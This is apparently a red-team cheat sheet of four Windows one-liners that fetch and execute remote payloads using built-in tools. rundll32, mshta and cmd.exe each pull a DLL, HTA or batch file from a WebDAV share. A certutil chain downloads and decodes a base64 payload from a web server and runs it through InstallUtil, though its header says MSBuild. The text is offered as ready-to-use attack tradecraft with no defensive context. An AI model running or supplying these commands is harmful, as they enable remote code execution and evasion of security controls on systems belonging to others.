### rundll32
`rundll32 \\webdavserver\folder\payload.dll,entrypoint`

### MSHTA
`mshta \\webdavserver\folder\payload.hta`

### DLL payload -> Certutil -> MSBUILD
`certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.dll & C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil /logfile= /LogToConsole=false /u payload.dll`

### Remote batch file
`cmd.exe /k < \\webdavserver\folder\batchfile.txt`